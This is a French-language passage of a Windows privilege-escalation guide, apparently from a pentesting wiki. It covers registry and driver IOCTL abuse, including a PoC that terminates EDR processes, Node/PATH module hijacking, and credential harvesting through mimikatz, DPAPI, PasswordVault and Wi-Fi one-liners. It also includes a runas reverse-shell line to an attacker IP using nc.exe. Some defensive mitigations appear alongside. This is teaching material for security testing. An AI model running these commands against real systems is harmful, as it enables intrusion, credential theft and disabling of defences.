- **Atténuation à partir de Windows 8** : si la requête vise une **ruche non fiable** avec `RTL_QUERY_REGISTRY_DIRECT`, mais sans `RTL_QUERY_REGISTRY_TYPECHECK`, les appelants du noyau plantent avec `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Pour préserver la possibilité d’exploitation, recherchez des **clés accessibles en écriture par l’attaquant dans des ruches système fiables** au lieu de placer les valeurs sous `HKCU`.
- **Préparation dans une ruche fiable** : utilisez NtObjectManager pour énumérer les descendants accessibles en écriture de `\Registry\Machine`, puis relancez l’analyse avec un jeton **à faible intégrité** dupliqué afin de trouver les clés accessibles depuis des environnements en bac à sable :<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`** : une écriture directe de 8 octets dans un `int` de 4 octets corrompt les données adjacentes sur la pile et peut écraser partiellement un pointeur de rappel/de fonction proche.
- **`REG_SZ` / `REG_EXPAND_SZ`** : en mode direct, `EntryContext` doit pointer vers un `UNICODE_STRING`. Si le code charge d’abord un `REG_DWORD` contrôlé par l’attaquant dans une variable scalaire sur la pile, puis réutilise le même tampon pour lire une chaîne, l’attaquant contrôle `Length`/`MaximumLength` et influence partiellement le pointeur `Buffer`, ce qui produit une écriture dans le noyau partiellement contrôlée.
- **`REG_BINARY`** : pour les données binaires volumineuses, le mode direct traite le premier `LONG` à `EntryContext` comme une taille de tampon signée. Si une lecture précédente de `REG_DWORD` laisse une valeur contrôlée par l’attaquant **négative** dans le scalaire réutilisé, la requête `REG_BINARY` suivante copie directement les octets de l’attaquant par-dessus les emplacements de pile adjacents, ce qui constitue souvent la voie la plus simple pour écraser entièrement un pointeur de rappel.

Un motif de recherche particulièrement pertinent : **des lectures de registre hétérogènes dans la même variable de pile sans la réinitialiser**. Recherchez `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, les pointeurs `EntryContext` réutilisés et les chemins de code où la première lecture du registre détermine si une seconde lecture a lieu.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Exploitation de l’absence de FILE_DEVICE_SECURE_OPEN sur les objets périphériques (élévation de privilèges + neutralisation de l’EDR)

Certains pilotes tiers signés créent leur objet périphérique avec un SDDL robuste via IoCreateDeviceSecure, mais oublient de définir FILE_DEVICE_SECURE_OPEN dans DeviceCharacteristics. Sans cet indicateur, la DACL sécurisée n’est pas appliquée lorsque le périphérique est ouvert via un chemin comportant un composant supplémentaire, ce qui permet à tout utilisateur sans privilèges d’obtenir un handle en utilisant un chemin d’espace de noms tel que :<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\an'importe quoi
- \\ .\\amsdk\\anyfile (dans un cas réel)

Une fois que l’utilisateur peut ouvrir le périphérique, il est possible d’exploiter les IOCTL privilégiés exposés par le pilote pour élever ses privilèges et effectuer des altérations. Voici des exemples de capacités observées dans la nature :
- Renvoyer des handles avec tous les droits vers des processus arbitraires (vol de jeton / shell SYSTEM via DuplicateTokenEx/CreateProcessAsUser).
- Lecture/écriture brute sans restriction sur le disque (altération hors ligne, astuces de persistance au démarrage).
- Terminer des processus arbitraires, y compris Protected Process/Light (PP/PPL), permettant de neutraliser un antivirus/EDR depuis l’espace utilisateur via le noyau.

Structure minimale d’une preuve de concept (mode utilisateur) :
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Mesures d’atténuation pour les développeurs
- Définissez toujours FILE_DEVICE_SECURE_OPEN lors de la création d’objets périphériques destinés à être protégés par une DACL.
- Vérifiez le contexte de l’appelant pour les opérations privilégiées. Ajoutez des vérifications PP/PPL avant d’autoriser la terminaison de processus ou le renvoi de handles.
- Limitez les IOCTL (masques d’accès, METHOD_*, validation des entrées) et envisagez des modèles faisant appel à un courtier plutôt que des privilèges directs du noyau.

Pistes de détection pour les défenseurs
- Surveillez les ouvertures depuis le mode utilisateur de noms de périphériques suspects (p. ex. \\ .\\amsdk*) ainsi que les séquences d’IOCTL spécifiques révélatrices d’abus.
- Appliquez la liste de blocage des pilotes vulnérables de Microsoft (HVCI/WDAC/Smart App Control) et maintenez vos propres listes d’autorisation et de blocage.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Détournement de DLL via PATH

Si vous disposez de **droits d’écriture dans un dossier figurant dans PATH** , vous pourriez détourner une DLL chargée par un processus et **élever vos privilèges**.<sup>[[2]](#references)</sup>

Vérifiez les autorisations de tous les dossiers figurant dans PATH :

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Pour en savoir plus sur l’exploitation de cette vérification :


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Détournement de la résolution des modules Node.js / Electron via `C:\node_modules`

Il s’agit d’une variante de **recherche de chemin non contrôlée sous Windows** qui touche les applications **Node.js** et **Electron** lorsqu’elles effectuent un import sans chemin explicite tel que `require("foo")` et que le module attendu est **introuvable**.<sup>[[20]](#references)</sup>

Node recherche les paquets en remontant l’arborescence et en vérifiant les dossiers `node_modules` de chaque répertoire parent. Sous Windows, cette recherche peut atteindre la racine du lecteur ; ainsi, une application lancée depuis `C:\Users\Administrator\project\app.js` peut finir par sonder :<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Si un **utilisateur disposant de faibles privilèges** peut créer `C:\node_modules`, il peut y déposer un fichier malveillant `foo.js` (ou un dossier de paquet) et attendre qu’un **processus Node/Electron doté de privilèges plus élevés** tente de résoudre la dépendance manquante. La charge utile s’exécute dans le contexte de sécurité du processus victime ; il s’agit donc d’une **élévation locale de privilèges (LPE)** dès lors que la cible s’exécute en tant qu’administrateur, depuis une tâche planifiée ou un service avec élévation de privilèges, ou depuis une application de bureau privilégiée lancée automatiquement.

C’est particulièrement fréquent lorsque :

- une dépendance est déclarée dans `optionalDependencies`<sup>[[22]](#references)</sup>
- une bibliothèque tierce encapsule `require("foo")` dans un bloc `try/catch` et poursuit l’exécution en cas d’échec
- un paquet a été supprimé des versions de production, omis lors de l’empaquetage ou n’a pas été installé correctement
- l’appel vulnérable à `require()` se trouve profondément dans l’arborescence des dépendances plutôt que dans le code de l’application principale

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Recherche de cibles vulnérables

Utilisez **Procmon** pour confirmer le chemin de résolution :<sup>[[23]](#references)</sup>

- Filtrez par `Process Name` = exécutable cible (`node.exe`, EXE de l’application Electron ou processus enveloppe)
- Filtrez par `Path` `contains` `node_modules`
- Concentrez-vous sur `NAME NOT FOUND` et sur la dernière ouverture réussie sous `C:\node_modules`

Motifs utiles à rechercher lors de l’examen du code dans les fichiers `.asar` décompressés ou dans les sources de l’application :

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### Exploitation

1. Identifiez le **nom du paquet manquant** à partir de Procmon ou de l’examen des sources.
2. Créez le répertoire de recherche à la racine s’il n’existe pas déjà :

```powershell
mkdir C:\node_modules
```

3. Déposez un module portant exactement le nom attendu :

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Déclenchez l’application victime. Si elle tente d’exécuter `require("foo")` et que le module légitime est absent, Node peut charger `C:\node_modules\foo.js`.

Parmi les exemples réels de modules facultatifs manquants correspondant à ce schéma figurent `bluebird` et `utf-8-validate`, mais la **technique** est réutilisable : trouvez n’importe quel **import sans chemin explicite manquant** qu’un processus Node/Electron Windows privilégié tentera de résoudre.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Idées de détection et de renforcement de la sécurité

- Déclenchez une alerte lorsqu’un utilisateur crée `C:\node_modules` ou y écrit de nouveaux fichiers ou paquets `.js`.
- Recherchez les processus à intégrité élevée qui lisent depuis `C:\node_modules\*`.
- Incluez toutes les dépendances d’exécution en production et vérifiez l’utilisation de `optionalDependencies`.
- Examinez le code tiers pour repérer les modèles silencieux `try { require("...") } catch {}`.
- Désactivez les vérifications facultatives lorsque la bibliothèque le permet (par exemple, certains déploiements de `ws` peuvent éviter la vérification de l’ancien module `utf-8-validate` avec `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Réseau

### <span class="translation-source-anchor" id="shares"></span>Partages

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Fichier hosts

Recherchez les autres ordinateurs connus codés en dur dans le fichier hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Interfaces réseau et DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Ports ouverts

Vérifiez de l’extérieur la présence de **services restreints**

```bash
netstat -ano #Opened ports?
```

Pour un processus en écoute local, associez son PID au propriétaire du processus, au chemin de l’exécutable et à tout service ou tâche planifiée qui le démarre. Un service de contrôle à distance peut donner accès en tant qu’utilisateur du bureau uniquement si ses mécanismes d’authentification et de contrôle des commandes le permettent. Une application TCP personnalisée exécutée sous un compte à privilèges élevés constitue une cible d’examen distincte : le processus en écoute et le chemin du binaire sont des pistes passives, tandis qu’une voie authentifiée d’exploitation d’une corruption mémoire nécessite l’analyse de ce binaire précis et des entrées auxquelles il peut accéder. Si un port exposé semble appartenir à un processus système, comparez-le à [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) avant d’attribuer le service d’arrière-plan ; une règle de transfert seule ne prouve pas que la destination est accessible ou vulnérable.

### <span class="translation-source-anchor" id="routing-table"></span>Table de routage

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Table ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Règles du pare-feu

[**Consultez cette page pour les commandes liées au pare-feu**](../basic-cmd-for-pentesters.md#firewall) **(lister les règles, créer des règles, désactiver, désactiver...)**

Plus de[ commandes d’énumération réseau ici](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Sous-système Windows pour Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Le binaire `bash.exe` se trouve également dans `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Si vous obtenez les droits root, vous pouvez écouter sur n’importe quel port (la première fois que vous utilisez `nc.exe` pour écouter sur un port, une fenêtre graphique vous demandera si `nc` doit être autorisé par le pare-feu).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Pour lancer facilement bash en tant que root, vous pouvez essayer `--default-user root`

Vous pouvez explorer le système de fichiers `WSL` dans le dossier `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Être `root` sous Linux dans WSL ne confère pas à lui seul les droits d’administrateur Windows. Si l’identité Windows actuelle peut lire le système de fichiers d’une distribution, examinez les fichiers d’historique du shell (y compris `/root/.bash_history`) pour repérer les commandes susceptibles d’avoir enregistré des identifiants ; l’élévation de privilèges nécessite toujours un compte valide doté de privilèges supérieurs et une méthode d’authentification autorisée. L’organisation `LocalState\rootfs` concerne les anciennes installations de WSL ; WSL 2 stocke généralement la distribution dans un [disque virtuel `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space). Commencez donc par identifier la distribution et le chemin de stockage réels. Évitez d’afficher le contenu de l’historique lors d’une énumération automatisée.

## <span class="translation-source-anchor" id="windows-credentials"></span>Identifiants Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Identifiants Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Considérez `DefaultUserName` et `DefaultDomainName` comme des informations sur le compte, et non comme des identifiants. Une valeur non vide de `DefaultPassword` ou `AltDefaultPassword` constitue une découverte de mot de passe en clair dans le registre. Si `AutoAdminLogon=1` mais qu’aucun mot de passe en clair n’est lisible, il ne s’agit que d’une piste : [Sysinternals Autologon peut stocker le mot de passe sous forme de secret LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), et les lectures ordinaires du registre ne permettent pas d’établir si ce secret existe ou peut être récupéré. Vérifiez les droits d’accès et la configuration réelle de l’ouverture de session avant de signaler une exposition d’identifiants.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Gestionnaire d’identifiants / coffre-fort Windows

Depuis [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Le coffre-fort Windows stocke les identifiants utilisés par **Windows** pour **ouvrir automatiquement une session des utilisateurs** sur des serveurs, des sites Web et d’autres programmes. À première vue, on pourrait croire que les utilisateurs peuvent enregistrer des identifiants pour des sites comme Facebook, Twitter ou Gmail et demander aux navigateurs d’ouvrir automatiquement une session, mais ce n’est pas ainsi que cela fonctionne.

Le coffre-fort Windows stocke les identifiants que Windows peut utiliser pour ouvrir automatiquement une session des utilisateurs, ce qui signifie que toute **application Windows ayant besoin d’identifiants pour accéder à une ressource** (un serveur ou un site Web) **peut utiliser ce Gestionnaire d’identifiants** et le coffre-fort Windows, et ainsi utiliser les identifiants fournis au lieu de demander constamment aux utilisateurs de saisir leur nom d’utilisateur et leur mot de passe.

À moins que les applications n’interagissent avec le Gestionnaire d’identifiants, je ne pense pas qu’elles puissent utiliser les identifiants associés à une ressource donnée. Ainsi, si votre application veut utiliser le coffre-fort, elle doit d’une manière ou d’une autre **communiquer avec le Gestionnaire d’identifiants et demander les identifiants de cette ressource** dans le coffre-fort de stockage par défaut.

Utilisez `cmdkey` pour répertorier les identifiants enregistrés sur la machine.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Vous pouvez ensuite utiliser `runas` avec l’option `/savecred` pour utiliser les identifiants enregistrés. L’exemple suivant appelle un exécutable distant via un partage SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Utilisation de `runas` avec un ensemble d’identifiants fourni.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Notez que mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), ou depuis le [module PowerShell d’Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>Coffre de mots de passe UWP / Gestionnaire d’identifiants

Les applications UWP modernes de Windows, Microsoft Edge et les services système modernes stockent les jetons d’authentification et les mots de passe en clair dans le `PasswordVault` (également exposé sous le nom de `Web Credentials` dans `vaultcmd`) de la plateforme Windows universelle (UWP). Cet espace de stockage est isolé par session et peut être déchiffré nativement sans droits d’administration ni `SeDebugPrivilege`.

Exécutez cette commande PowerShell dans la session active de l’utilisateur pour extraire et déchiffrer instantanément tous les noms d’utilisateur et mots de passe en clair enregistrés :

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

La **Data Protection API (DPAPI)** fournit une méthode de chiffrement symétrique des données, principalement utilisée dans le système d’exploitation Windows pour le chiffrement symétrique des clés privées asymétriques. Ce chiffrement s’appuie sur un secret utilisateur ou système qui contribue fortement à l’entropie.

**La DPAPI permet de chiffrer les clés à l’aide d’une clé symétrique dérivée des secrets de connexion de l’utilisateur**. Dans les scénarios de chiffrement système, elle utilise les secrets d’authentification du domaine du système.

Les clés RSA utilisateur chiffrées avec la DPAPI sont stockées dans le répertoire `%APPDATA%\Microsoft\Protect\{SID}`, où `{SID}` représente l’[identifiant de sécurité](https://en.wikipedia.org/wiki/Security_Identifier) de l’utilisateur. **La clé DPAPI, placée avec la clé principale qui protège les clés privées de l’utilisateur dans le même fichier**, se compose généralement de 64 octets de données aléatoires. (Il est important de noter que l’accès à ce répertoire est restreint, ce qui empêche d’en afficher le contenu avec la commande `dir` dans CMD, même s’il peut être affiché avec PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Vous pouvez utiliser le **module mimikatz** `dpapi::masterkey` avec les arguments appropriés (`/pvk` ou `/rpc`) pour le déchiffrer.

Les **fichiers d’identifiants protégés par le mot de passe principal** se trouvent généralement dans :

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Vous pouvez utiliser le **module mimikatz** `dpapi::cred` avec le paramètre `/masterkey` approprié pour le déchiffrer.\
Vous pouvez **extraire de nombreuses** **clés principales** DPAPI de la **mémoire** avec le module `sekurlsa::dpapi` (si vous êtes root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Identifiants PowerShell

Les **identifiants PowerShell** sont souvent utilisés pour les tâches de **script** et d’automatisation afin de stocker facilement des identifiants chiffrés. Ils sont protégés par **DPAPI**, ce qui signifie généralement qu’ils ne peuvent être déchiffrés que par le même utilisateur sur le même ordinateur que celui sur lequel ils ont été créés.

Un identifiant exporté peut porter un nom de fichier quelconque ou se trouver à un chemin `.xml`. Lorsqu’un script ou un inventaire de fichiers en indique un, recherchez le véritable répertoire de profil du compte au lieu de supposer qu’il s’agit de `C:\Users` : [Windows peut placer les profils ailleurs](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Un fichier lisible n’est qu’un indice ; [sous Windows, `Export-Clixml` lie un identifiant chiffré à l’utilisateur et à l’ordinateur qui l’ont exporté](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), et tout compte récupéré doit disposer séparément de droits valides sur le service visé. Examinez d’abord les chemins et les ACL, sans afficher les valeurs chiffrées ou en clair lors des opérations d’inventaire courantes.

Pour **déchiffrer** un identifiant PowerShell à partir du fichier qui le contient, vous pouvez procéder ainsi :

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Connexions RDP enregistrées

Vous pouvez les trouver sur `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
et dans `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Commandes récemment exécutées

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Gestionnaire d’informations d’identification du Bureau à distance**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Utilisez le module `dpapi::rdg` de **Mimikatz** avec la `/masterkey` appropriée pour **déchiffrer les fichiers .rdg**\
Vous pouvez **extraire de nombreuses clés principales DPAPI** de la mémoire avec le module `sekurlsa::dpapi` de Mimikatz

**mRemoteNG utilise un magasin de connexions différent.** Examinez les fichiers XML lisibles dans `%APPDATA%\mRemoteNG` et les Documents de l’utilisateur, y compris les fichiers aux noms courants tels que `config.xml`. Identifiez le schéma de connexion et les attributs `Password` chiffrés avant de considérer un fichier XML comme une piste d’identifiants. La valeur stockée n’est pas un mot de passe DPAPI/RDCMan ; sa récupération dépend des paramètres de chiffrement du fichier et de l’utilisation éventuelle d’un mot de passe principal personnalisé. Évitez d’afficher les valeurs chiffrées lors d’une énumération étendue.

Les **exports de profils Remote Desktop Plus** peuvent également être lisibles dans les répertoires utilisateur ou dans un dossier d’administration partagé. Un export ancien `profiles.xml` contient des entrées `Data/Profile` avec les éléments `ProfileName`, `Password` et `Secure`. Considérez un élément de mot de passe non vide comme une piste d’identifiants, sans l’afficher ni supposer qu’il est en texte brut : [la documentation du fournisseur](https://www.donkz.nl/) indique que la protection du profil peut être liée au compte et à l’ordinateur ayant servi à le créer, ou être configurée de manière moins stricte. Vérifiez l’origine du fichier et les conditions de récupération avant de vous y fier.

### <span class="translation-source-anchor" id="sticky-notes"></span>Notes autocollantes

Les utilisateurs se servent souvent de l’application Notes autocollantes sur les postes de travail Windows pour **enregistrer des mots de passe** et d’autres informations, sans se rendre compte qu’il s’agit d’un fichier de base de données. Ce fichier se trouve à `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` et mérite toujours d’être recherché et examiné.

Il arrive que les utilisateurs enregistrent des mots de passe et d’autres informations dans des applications de notes autocollantes. L’application Notes autocollantes empaquetée de Microsoft stocke généralement les notes à l’emplacement `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` ; les applications plus anciennes ou différentes peuvent utiliser d’autres emplacements dans le profil utilisateur, notamment LevelDB. Identifiez l’application installée et le format de stockage avant de conclure à l’absence de notes parce qu’un fichier SQLite est manquant.

Si Notes autocollantes utilise la journalisation anticipée (WAL) de SQLite, une copie de `plum.sqlite` seule peut ne pas inclure les notes récemment validées. Conservez le fichier `plum.sqlite-wal` correspondant avec une copie cohérente de la base de données, et incluez `plum.sqlite-shm` s’il est disponible ; l’index de mémoire partagée peut être recréé, mais le WAL fait partie de l’état persistant de la base de données. Consultez [la documentation WAL de SQLite](https://www.sqlite.org/wal.html). Une note contenant un nom de compte ou un mot de passe n’est qu’un indice de présence d’identifiants : vérifiez séparément le compte, les accès autorisés et la réutilisation du mot de passe. Un enregistrement chiffré de gestionnaire de mots de passe nécessite en outre sa véritable clé de déchiffrement et une interprétation propre à l’application avant de pouvoir établir l’existence d’une connexion avec des privilèges supérieurs.

### AppCmd.exe

**Notez que, pour récupérer des mots de passe à partir d’AppCmd.exe, vous devez être administrateur et exécuter le programme avec un niveau d’intégrité élevé.**\
**AppCmd.exe** se trouve dans le répertoire `%systemroot%\system32\inetsrv\`.\
Si ce fichier existe, il est possible que des **identifiants** aient été configurés et puissent être **récupérés**.

Ce code a été extrait de [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1) :

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Vérifiez si `C:\Windows\CCM\SCClient.exe` existe.\
Les programmes d’installation sont **exécutés avec les privilèges SYSTEM**, et beaucoup sont vulnérables au **chargement latéral de DLL (informations provenant de** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Fichiers et Registre (identifiants)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Traces d’identifiants dans le Registre laissées par des outils d’assistance

Certaines anciennes installations d’assistance à distance conservent des noms de valeurs liés aux mots de passe sous des clés de Registre fixes propres à l’application. Par exemple, selon [l’explication du fournisseur sur la clé de Registre](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988), `SecurityPasswordAES` de TeamViewer désignait un mot de passe de session statique configuré dans les versions antérieures à la version 9. Un marqueur de nom de valeur n’est qu’un indice à examiner : vérifiez la version installée, les données lisibles de la valeur, le format et le comportement d’authentification actuel avant d’évaluer ces identifiants. Passer d’un mot de passe d’assistance à distance à un compte Windows plus privilégié nécessite également que le mot de passe soit effectivement réutilisé et que l’accès à ce compte soit autorisé. Évitez d’inclure du texte chiffré et des mots de passe récupérés dans les résultats d’énumération courants.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Tableurs partagés avec des feuilles protégées

